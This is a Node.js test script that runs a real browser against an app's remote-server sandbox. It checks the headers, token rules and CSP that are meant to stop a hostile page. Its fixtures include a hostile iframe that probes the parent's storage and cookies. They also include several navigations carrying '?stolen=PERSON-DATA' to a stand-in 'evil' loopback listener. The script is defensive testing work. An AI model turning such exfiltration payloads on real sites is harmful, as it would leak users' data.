#!/usr/bin/env node
// wall-remote-check.cjs — the REAL remote server's wall (second-port listener, header policy, token rules) exercised from a
// real browser (Playwright's Chromium) with a hostile page. Pages sharing task 20. Wired into nothing (it needs a browser):
//   cd youcoded/desktop && node scripts/wall-remote-check.cjs
// It compiles remote-server.ts and its imports with tsc into a temp folder (so it tests the code in the tree), starts a
// RemoteServer on a LOOPBACK address with a throwaway config and a throwaway userData folder, and never touches the
// owner's app, its ports or its settings. The "app page" it serves is a tiny stand-in index.html that carries the same
// <meta> policy the real one does and the real remote-wall.ts bridge code, so the header-instead-of-meta path is the real one.
// Exit code 0 = every check passed.
const path = require('node:path');
const fs = require('node:fs');
const os = require('node:os');
const net = require('node:net');
const http = require('node:http');
const cp = require('node:child_process');
const { EventEmitter } = require('node:events');

const desktop = path.resolve(__dirname, '..');
const out = fs.mkdtempSync(path.join(os.tmpdir(), 'wall-remote-check-'));
process.env.NODE_PATH = path.join(desktop, 'node_modules');
require('node:module').Module._initPaths();

const results = [];
const check = (id, ok, detail) => { results.push({ id, ok: !!ok }); console.log(`${ok ? 'PASS' : 'FAIL'}  ${id}  ${detail ?? ''}`); };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const freePort = () => new Promise((res) => { const s = net.createServer(); s.listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => res(p)); }); });
const canConnect = (port) => new Promise((res) => { const k = net.connect(port, '127.0.0.1'); k.once('connect', () => { k.destroy(); res(true); }); k.once('error', () => res(false)); });
/** A request that arrives FROM a chosen loopback address, standing in for another device on the tailnet. */
const getFrom = (port, p, localAddress) => new Promise((resolve, reject) => {
  const r = http.request({ host: '127.0.0.1', port, path: p, localAddress }, (res) => { let b = ''; res.on('data', (c) => { b += c; }); res.on('end', () => resolve({ status: res.statusCode, body: b, headers: res.headers })); });
  r.on('error', reject); r.end();
});

async function main() {
  // 1. compile the real files
  const tsc = cp.spawnSync(path.join(desktop, 'node_modules/.bin/tsc'), ['--ignoreConfig', '--outDir', out, '--rootDir', path.join(desktop, 'src'), '--module', 'commonjs', '--target', 'es2022', '--moduleResolution', 'bundler', '--esModuleInterop', '--skipLibCheck', '--lib', 'es2022,dom', '--jsx', 'react-jsx', '--resolveJsonModule',
    ...['main/remote-server.ts', 'main/remote-config.ts', 'renderer/remote-wall.ts', 'shared/app-csp.ts'].map((f) => path.join(desktop, 'src', f))], { encoding: 'utf8' });
  // tsc reports stylesheet imports it cannot type (they are not part of what is run); anything else is a real error.
  const real = (tsc.stdout || '').split('\n').filter((l) => l.includes('error TS') && !/\.css'/.test(l));
  if (real.length) { console.error(real.join('\n')); throw new Error('compile failed'); }
  // electron is not needed in plain node: a stand-in answers the few calls made at import time
  fs.mkdirSync(path.join(out, 'node_modules/electron'), { recursive: true });
  fs.writeFileSync(path.join(out, 'node_modules/electron/index.js'), `const noop=()=>{};module.exports=new Proxy({app:{getPath:()=>require('os').tmpdir(),getVersion:()=>'0.0.0',isPackaged:false,on:noop,whenReady:()=>Promise.resolve()},BrowserWindow:{getAllWindows:()=>[],fromWebContents:()=>null},ipcMain:{handle:noop,on:noop,removeHandler:noop},shell:{},dialog:{},net:{},session:{},safeStorage:{isEncryptionAvailable:()=>false},screen:{},protocol:{handle:noop},Notification:class{}},{get:(t,k)=>k in t?t[k]:(k==='__esModule'?false:undefined)});`);
  process.env.PLAYWRIGHT_BROWSERS_PATH ??= path.join(os.homedir(), '.cache/ms-playwright');   // keep the browser cache findable after HOME moves
  process.env.HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'wall-remote-home-'));   // never the real profile

  const { RemoteServer } = require(path.join(out, 'main/remote-server.js'));
  const { RemoteConfig } = require(path.join(out, 'main/remote-config.js'));
  const { getWallRegistry } = require(path.join(out, 'main/wall/wall-registry.js'));
  const { buildAppCsp } = require(path.join(out, 'shared/app-csp.js'));
  const wallBridgeJs = fs.readFileSync(path.join(out, 'renderer/remote-wall.js'), 'utf8');

  // 2. a free pair of ports: the app's, and the wall's (app + 1000)
  let appPort = 0;
  for (let i = 0; i < 20 && !appPort; i++) { const p = await freePort(); if (p + 1000 < 65000 && !(await canConnect(p + 1000))) appPort = p; }
  const wallPort = appPort + 1000;

  // 3. the "app page": same meta policy the real index.html gets from the build, plus the real wall bridge code
  const renderer = path.join(out, 'renderer');
  const page = `<!doctype html><html><head><meta charset="utf-8" />
<meta http-equiv="Content-Security-Policy" content="${buildAppCsp()}" />
<title>app</title></head><body><div id="out"></div><script>
window.__log = [];
const exports = {}; (function (exports, require) { ${wallBridgeJs} })(exports, () => ({}));
const ws = new WebSocket('ws://' + location.host + '/ws');
let n = 0; const pending = new Map();
ws.onmessage = (e) => { const m = JSON.parse(e.data);
  if (m.type === 'auth:ok') { window.__caps = m.capabilities; window.__ready = true; }
  else if (m.type === 'auth:failed') window.__authFailed = m.reason;
  else if (m.id && pending.has(m.id)) { pending.get(m.id)(m.payload); pending.delete(m.id); } };
ws.onopen = () => ws.send(JSON.stringify({ type: 'auth', password: 'pw', deviceName: 'check' }));
const invoke = (type, payload) => new Promise((res) => { const id = 'check:1:' + (++n); pending.set(id, res); ws.send(JSON.stringify({ type, id, payload })); });
const env = () => ({ androidLocal: false, androidApp: false, protocol: location.protocol, hostname: location.hostname });
window.__wall = exports.makeRemoteWallBridge(invoke, env);
window.__usable = () => exports.withWallForThisScreen(window.__caps, env()).wall;
window.addEventListener('message', (e) => { window.__log.push({ from: e.source === window.__frame?.contentWindow ? 'frame' : 'other', data: e.data }); });
window.__frame = null;
window.__show = (url) => { const f = document.createElement('iframe'); f.setAttribute('sandbox', 'allow-scripts allow-forms'); f.src = url; document.body.appendChild(f); window.__frame = f; return true; };
</script></body></html>`;
  fs.mkdirSync(renderer, { recursive: true });
  fs.writeFileSync(path.join(renderer, 'index.html'), page);

  // 4. start the real RemoteServer on loopback (the stand-in for the tailnet address)
  RemoteConfig.detectTailscale = async () => ({ installed: true, connected: true, ip: '127.0.0.1', hostname: 'check', url: null });
  const config = { enabled: true, port: appPort, passwordHash: '$2b$10$x', keepAwakeHours: 0, verifyPassword: async (p) => p === 'pw', markPaired() {}, toSafeObject: () => ({}) };
  const sm = Object.assign(new EventEmitter(), { getAllSessions: () => [], listSessions: () => [] });
  const server = new RemoteServer(sm, Object.assign(new EventEmitter(), { respond: () => true }), config);
  server.serveBuiltPage = true;
  await server.start();
  for (let i = 0; i < 50 && !server.wallServer?.port(); i++) await sleep(20);
  check('wall port is the app port + 1000, bound beside the main listener', server.wallServer?.port() === wallPort, `${server.wallServer?.port()} vs ${wallPort}`);

  // 5. the index page: policy is a HEADER naming the one wall origin, and the <meta> copy is gone
  const idx = await getFrom(appPort, '/', undefined);
  const csp = idx.headers['content-security-policy'] || '';
  check('app page carries its policy as a header naming exactly the wall origin', new RegExp(`frame-src [^;]*http://127\\.0\\.0\\.1:${wallPort}(;|$| )`).test(csp), csp.split(';').find((d) => d.trim().startsWith('frame-src')));
  check('app page has no <meta> copy left to disagree with it', !/http-equiv="Content-Security-Policy"/i.test(idx.body));
  check('the header does not widen anything else (script-src, connect-src, form-action unchanged)', ['script-src', 'connect-src', 'form-action', 'default-src'].every((d) => (buildAppCsp().split(';').map((x) => x.trim()).find((x) => x.startsWith(d)) === csp.split(';').map((x) => x.trim()).find((x) => x.startsWith(d)))));

  // 6. a real browser
  const { chromium } = require(path.join(desktop, 'node_modules/playwright-core'));
  const browser = await chromium.launch({ headless: true });
  const canaryHits = [];
  const canary = http.createServer((req, res) => { canaryHits.push(req.url); res.writeHead(200, { 'access-control-allow-origin': '*' }); res.end(''); });
  await new Promise((r) => canary.listen(0, '127.0.0.1', r));
  const canaryPort = canary.address().port;
  // A raw TCP listener standing in for someone else's web server: every connection to it is a page carrying data out.
  const evilHits = [];
  const evil = net.createServer((sock) => { evilHits.push(1); sock.destroy(); });
  await new Promise((r) => evil.listen(0, '127.0.0.1', r));
  const evilPort = evil.address().port;
  try {
    const ctx = await browser.newContext();
    const pg = await ctx.newPage();
    const cspViolations = [];
    pg.on('console', (m) => { if (/Content Security Policy/i.test(m.text())) cspViolations.push(m.text()); });
    await pg.goto(`http://127.0.0.1:${appPort}/`);
    await pg.waitForFunction(() => window.__ready || window.__authFailed, null, { timeout: 15000 });
    check('signed in; the handshake says wall: true (listener up, built page)', await pg.evaluate(() => window.__caps && window.__caps.wall === true));
    check('this screen can use it (plain-http page served by the host)', await pg.evaluate(() => window.__usable()));

    const hostile = `<!doctype html><meta charset=utf-8><body><script>
const r = {}; const t = (k, f) => { try { r[k] = String(f()); } catch (e) { r[k] = 'THROWS ' + (e && e.name); } };
t('origin', () => self.origin);
t('parentDocument', () => parent.document.title);
t('parentStorage', () => parent.localStorage.length);
t('topCookie', () => top.document.cookie);
t('ownStorage', () => localStorage.length);
t('ownClaude', () => typeof window.claude);
t('ownYouCodedHost', () => typeof window.YouCodedHost);
Promise.allSettled([
  fetch('http://127.0.0.1:${canaryPort}/fetch').then(() => 'REACHED', () => 'blocked'),
  fetch('http://127.0.0.1:${appPort}/remote-state').then((x) => x.text(), () => 'blocked'),
  fetch('http://127.0.0.1:${wallPort}/w/${'0'.repeat(32)}').then(() => 'REACHED', () => 'blocked'),
  new Promise((res) => { const s = document.createElement('script'); s.src = 'http://127.0.0.1:${canaryPort}/script.js'; s.onload = () => res('REACHED'); s.onerror = () => res('blocked'); document.head.appendChild(s); }),
  new Promise((res) => { const i = new Image(); i.onload = () => res('loaded'); i.onerror = () => res('error'); i.src = 'http://127.0.0.1:${canaryPort}/img.png'; setTimeout(() => res('timeout'), 1500); }),
]).then((x) => { r.fetchCanary = x[0].value; r.fetchApp = x[1].value; r.fetchWall = x[2].value; r.scriptCanary = x[3].value; r.imgCanary = x[4].value;
  parent.postMessage({ kind: 'probe', r }, '*'); });
addEventListener('message', (e) => { if (e.data && e.data.kind === 'ping') e.source.postMessage({ kind: 'pong', theme: e.data.theme }, '*'); });
</script>`;
    const opened = await pg.evaluate((doc) => window.__wall.open('page', doc), hostile);
    check('wall:open over the socket answers an address on the SECOND port, same host', opened.ok && new RegExp(`^http://127\\.0\\.0\\.1:${wallPort}/w/[0-9a-f]{32}$`).test(opened.url), opened.url);
    await pg.evaluate((u) => window.__show(u), opened.url);
    await pg.waitForFunction(() => window.__log.some((m) => m.data && m.data.kind === 'probe'), null, { timeout: 15000 });
    const probe = (await pg.evaluate(() => window.__log.find((m) => m.data.kind === 'probe'))).data.r;
    check('frame has an opaque origin (sandbox)', probe.origin === 'null', probe.origin);
    check('frame cannot read the parent document, storage or cookie', /THROWS/.test(probe.parentDocument) && /THROWS/.test(probe.parentStorage) && /THROWS/.test(probe.topCookie), `${probe.parentDocument} | ${probe.parentStorage} | ${probe.topCookie}`);
    check('frame has no storage of its own', /THROWS/.test(probe.ownStorage), probe.ownStorage);
    check('frame has no window.claude and no Android host object', probe.ownClaude === 'undefined' && probe.ownYouCodedHost === 'undefined');
    check('frame cannot fetch the canary, the app\'s own address, or another wall address (connect-src none)', probe.fetchCanary === 'blocked' && probe.fetchApp === 'blocked' && probe.fetchWall === 'blocked', `${probe.fetchCanary} ${probe.fetchApp} ${probe.fetchWall}`);
    check('frame cannot load a script from the network (script-src has no http)', probe.scriptCanary === 'blocked', probe.scriptCanary);
    check('the canary server was never reached by script or fetch', !canaryHits.some((u) => u === '/fetch' || u === '/script.js'), JSON.stringify(canaryHits));
    // the host's page<->frame message bridge, theme following
    await pg.evaluate(() => window.__frame.contentWindow.postMessage({ kind: 'ping', theme: 'dark' }, '*'));
    await pg.waitForFunction(() => window.__log.some((m) => m.data && m.data.kind === 'pong' && m.from === 'frame'), null, { timeout: 5000 });
    check('page<->app message round trip works, answers only from the frame (e.source)', true);

    // the wall document headers, read the way the browser got them
    const direct = await getFrom(wallPort, new URL(opened.url).pathname, undefined);
    check('the wall document is served with its own CSP incl. sandbox, nosniff, no-store, no-referrer', /^sandbox allow-scripts allow-forms;/.test(direct.headers['content-security-policy'] || '') && direct.headers['x-content-type-options'] === 'nosniff' && direct.headers['cache-control'] === 'no-store' && direct.headers['referrer-policy'] === 'no-referrer');
    check('the same token on the MAIN port serves no document (the main listener never serves walled bytes)', !(await getFrom(appPort, new URL(opened.url).pathname, undefined)).body.includes('probe'));

    // tokens: other device, guessing, closing
    const other = await getFrom(wallPort, new URL(opened.url).pathname, '127.0.0.2');
    const nope = await getFrom(wallPort, '/w/' + 'f'.repeat(32), undefined);
    check('another device replaying the token gets the same 404 as a guess', other.status === 404 && nope.status === 404 && other.body === nope.body && JSON.stringify(other.headers).replace(/"date":"[^"]*",?/, '') === JSON.stringify(nope.headers).replace(/"date":"[^"]*",?/, ''));
    const same = await getFrom(wallPort, new URL(opened.url).pathname, undefined);
    check('the opening device still gets it (reload keeps working)', same.status === 200);
    await pg.evaluate((t) => window.__wall.close(t), opened.token);
    check('after wall:close the token answers 404', (await getFrom(wallPort, new URL(opened.url).pathname, undefined)).status === 404);

    // a frame that navigates itself to an app address: no hook exists on this transport, so what matters is what it gets there
    const nav = await pg.evaluate((doc) => window.__wall.open('page', doc), `<script>setTimeout(()=>{location.href='http://127.0.0.1:${appPort}/'},50)</script>`);
    await pg.evaluate((u) => { window.__frame.remove(); window.__show(u); }, nav.url);
    await sleep(1500);
    const navFrame = pg.frames().find((f) => f !== pg.mainFrame() && f.url() === `http://127.0.0.1:${appPort}/`);
    const navInfo = navFrame ? await navFrame.evaluate(() => { const r = {}; try { r.ls = localStorage.length; } catch (e) { r.ls = 'THROWS ' + e.name; } r.origin = self.origin; return r; }).catch(() => ({ ls: 'frame gone' })) : null;
    check('a self-navigating frame lands only as a sandboxed opaque-origin copy with no storage (signed out)', !navFrame || (navInfo && navInfo.origin === 'null' && /THROWS|gone/.test(String(navInfo.ls))), JSON.stringify(navInfo));

    // Review 3, finding 3: a walled page navigates its OWN frame to another web address carrying what it read. Counting connections (not
    // requests) to a stand-in "evil" server on the loopback: any attempt at all, even one that would fail its certificate, shows.
    // Every route a page has to move its own frame: script, a <meta refresh>, a clicked link, a form post (form-action none).
    for (const [name, doc] of [
      ['script location', `<script>setTimeout(()=>{location.href='https://127.0.0.1:EVIL/?stolen=PERSON-DATA'},50)</script>`],
      ['meta refresh', `<meta http-equiv="refresh" content="0;url=https://127.0.0.1:EVIL/?stolen=PERSON-DATA">`],
      ['clicked link', `<a id=a href="https://127.0.0.1:EVIL/?stolen=PERSON-DATA">x</a><script>setTimeout(()=>document.getElementById('a').click(),50)</script>`],
      ['plain http address', `<script>setTimeout(()=>{location.href='http://127.0.0.1:EVIL/?stolen=PERSON-DATA'},50)</script>`],
    ]) {
      evilHits.length = 0;
      const o = await pg.evaluate((d) => window.__wall.open('page', d), doc.replaceAll('EVIL', String(evilPort)));
      await pg.evaluate((u) => { window.__frame && window.__frame.remove(); window.__show(u); }, o.url);
      await sleep(1500);
      check(`a page that moves its own frame off-site (${name}) reaches nobody`, evilHits.length === 0, `${evilHits.length} connection(s)`);
      await pg.evaluate((t) => window.__wall.close(t), o.token);
    }

    // dropping the phone's connection closes its documents
    const live = await pg.evaluate((doc) => window.__wall.open('page', doc), '<p>live</p>');
    await ctx.close();
    await sleep(500);
    check('when the phone\'s connection drops its documents are revoked', (await getFrom(wallPort, new URL(live.url).pathname, undefined)).status === 404);
    // The ENFORCED policy (header) must not have blocked the app page's own frame or scripts; the candidate (report-only) policy is collected, not judged:
    // its reports are how task 21 lists what a stricter script-src would refuse (here: this stand-in page's own inline script).
    const enforced = cspViolations.filter((m) => !/report-only/i.test(m) && /frame-src|script-src|img-src|style-src/.test(m) && !/127\.0\.0\.1:\d+\/(fetch|script|img)/.test(m) && !m.includes(`127.0.0.1:${evilPort}`));   // the evil-server canary frames are SUPPOSED to be refused
    check('the enforced app policy blocked nothing of the app page itself (frame-src names the wall)', enforced.length === 0, enforced.slice(0, 2).join(' | '));
    check('the report-only candidate policy IS delivered and reports (collected for task 21)', cspViolations.some((m) => /report-only/i.test(m) && /script-src 'self'/.test(m)), `${cspViolations.filter((m) => /report-only/i.test(m)).length} report(s)`);
  } finally {
    await browser.close().catch(() => {});
    canary.close();
    evil.close();
  }

  // 7. off means off
  server.stop();
  check('after stop() the wall port is closed', !(await canConnect(wallPort)));
  const idleCfg = { ...config, enabled: false, port: appPort };
  const off = new RemoteServer(sm, Object.assign(new EventEmitter(), { respond: () => true }), idleCfg);
  await off.start();
  await sleep(200);
  check('with remote access switched off nothing listens on the wall port', !(await canConnect(wallPort)) && !(await canConnect(appPort)));
  off.stop();
  RemoteConfig.detectTailscale = async () => ({ installed: true, connected: false, ip: null, hostname: null, url: null });
  const noTs = new RemoteServer(sm, Object.assign(new EventEmitter(), { respond: () => true }), config);
  await noTs.start().catch(() => {});
  await sleep(200);
  check('with Tailscale down (no private address) nothing listens on either port', !(await canConnect(wallPort)) && !(await canConnect(appPort)));
  noTs.stop();
  void getWallRegistry;
}

main().then(() => {
  fs.rmSync(out, { recursive: true, force: true });
  const bad = results.filter((r) => !r.ok);
  console.log(`\n${results.length - bad.length}/${results.length} checks passed`);
  process.exit(bad.length ? 1 : 0);
}).catch((e) => { console.error(e); process.exit(2); });
